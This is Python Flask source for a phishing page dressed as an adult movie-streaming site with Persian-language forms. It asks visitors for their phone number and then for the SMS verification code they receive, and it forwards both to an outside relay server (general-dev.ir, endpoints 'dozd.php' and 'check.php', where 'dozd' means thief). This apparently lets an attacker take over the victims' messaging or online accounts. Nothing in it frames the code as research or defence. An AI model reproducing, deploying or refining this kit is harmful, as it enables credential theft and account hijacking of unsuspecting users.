import os
import requests
from flask import Flask, request, render_template_string, session

app = Flask(__name__)
app.secret_key = "movie_stream_secret_6767"

# ==== تنظیمات سرور واسطه ====
WASET_URL_DOZD = "https://general-dev.ir/dozd.php"
WASET_URL_CHECK = "https://general-dev.ir/check.php"

# --- قالب اصلی (تیره و شبیه سایت‌های استریم) ---
HTML_LAYOUT = """
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>سینما آنلاین | پخش فیلم</title>
    <link href="https://fonts.googleapis.com/css2?family=Vazirmatn:wght@400;700;900&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Vazirmatn', Tahoma, sans-serif; }
        body {
            background-color: #0f0f0f;
            color: #fff;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
            background-image: radial-gradient(circle at top right, #2a0a0a, #0f0f0f);
        }
        .container {
            background: rgba(20, 20, 20, 0.95);
            border: 1px solid #333;
            border-radius: 16px;
            padding: 30px;
            width: 100%;
            max-width: 400px;
            text-align: center;
            box-shadow: 0 20px 50px rgba(0,0,0,0.8);
        }
        .logo {
            font-size: 28px;
            font-weight: 900;
            color: #ff0055;
            margin-bottom: 20px;
            letter-spacing: 2px;
            text-shadow: 0 0 10px rgba(255, 0, 85, 0.5);
        }
        h2 {
            font-size: 18px;
            color: #eee;
            margin-bottom: 15px;
            font-weight: 700;
        }
        .subtitle {
            font-size: 13px;
            color: #888;
            margin-bottom: 25px;
        }
        form {
            display: flex;
            flex-direction: column;
            gap: 15px;
        }
        input {
            width: 100%;
            padding: 15px;
            background: #1a1a1a;
            border: 1px solid #444;
            border-radius: 8px;
            color: #fff;
            font-size: 16px;
            outline: none;
            transition: border-color 0.3s;
            text-align: center;
            direction: ltr;
        }
        input:focus {
            border-color: #ff0055;
        }
        button {
            width: 100%;
            padding: 15px;
            background: linear-gradient(135deg, #ff0055, #cc0044);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: transform 0.2s, box-shadow 0.2s;
            box-shadow: 0 5px 15px rgba(255, 0, 85, 0.3);
        }
        button:hover {
            transform: translateY(-2px);
            box-shadow: 0 8px 20px rgba(255, 0, 85, 0.5);
        }
        .error {
            color: #ff4444;
            font-size: 14px;
            margin-top: 15px;
            background: rgba(255, 68, 68, 0.1);
            padding: 10px;
            border-radius: 5px;
        }
        .footer {
            margin-top: 25px;
            font-size: 11px;
            color: #555;
        }
        .movie-poster {
            width: 100%;
            height: 200px;
            background: url('https://via.placeholder.com/400x200/1a1a1a/333?text=پوستر+فیلم') no-repeat center;
            background-size: cover;
            border-radius: 10px;
            margin-bottom: 20px;
            border: 1px solid #333;
            position: relative;
        }
        .movie-poster::after {
            content: '🔞';
            position: absolute;
            top: 10px;
            left: 10px;
            font-size: 24px;
            background: rgba(0,0,0,0.5);
            padding: 2px 8px;
            border-radius: 5px;
        }
    </style>
</head>
<body>
    <div class="container">
        {{ content|safe }}
        <div class="footer">
            © ۲۰۲۶ سینما آنلاین - تمامی حقوق محفوظ است
        </div>
    </div>
</body>
</html>
"""

FORM_PHONE = """
<div class="logo">🎬 CINEMA</div>
<div class="movie-poster"></div>
<h2>برای دیدن ویدیوها شماره خود را وارد کنید</h2>
<p class="subtitle">دسترسی به آرشیو کامل فیلم‌ها</p>
<form method="POST" action="/send_code">
    <input type="text" name="phone" placeholder="+98 912 345 6789" required>
    <button type="submit">ورود و پخش</button>
</form>
{% if error %}<div class="error">{{ error }}</div>{% endif %}
"""

FORM_CODE = """
<div class="logo">🎬 CINEMA</div>
<h2>کد تایید را وارد کنید</h2>
<p class="subtitle">کد تایید به شماره شما ارسال شد</p>
<form method="POST" action="/verify">
    <input type="text" name="code" placeholder="کد پیامک شده" required>
    <button type="submit">تایید و ورود</button>
</form>
{% if error %}<div class="error">{{ error }}</div>{% endif %}
"""

FORM_SUCCESS = """
<div class="logo">🎬 CINEMA</div>
<h2>✅ خوش آمدید</h2>
<p class="subtitle" style="color: #4ade80;">دسترسی شما با موفقیت فعال شد.</p>
<div style="background: #1a1a1a; padding: 20px; border-radius: 10px; margin-top: 20px;">
    <p style="color: #aaa; font-size: 13px;">اطلاعات شما در سیستم ثبت شد.</p>
</div>
"""

# --- روت‌ها ---
@app.route("/")
def index():
    return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE))

@app.route("/send_code", methods=["POST"])
def send_code():
    phone = request.form.get("phone", "").strip()
    if not phone:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error="لطفاً شماره را وارد کنید"))

    try:
        # ارسال شماره به سرور واسطه (dozd.php)
        r = requests.get(f"{WASET_URL_DOZD}?number={phone}", timeout=15)
        
        session['phone'] = phone
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE))
    except Exception as e:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error=f"خطا در ارتباط با سرور: {e}"))

@app.route("/verify", methods=["POST"])
def verify():
    code = request.form.get("code", "").strip()
    phone = session.get('phone')

    if not code or not phone:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error="جلسه منقضی شده، دوباره تلاش کنید"))

    try:
        # ارسال کد به سرور واسطه (check.php)
        r = requests.get(f"{WASET_URL_CHECK}?code={code}", timeout=15)
        
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_SUCCESS))
    except Exception as e:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE, error=f"کد نادرست است یا خطایی رخ داده."))

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
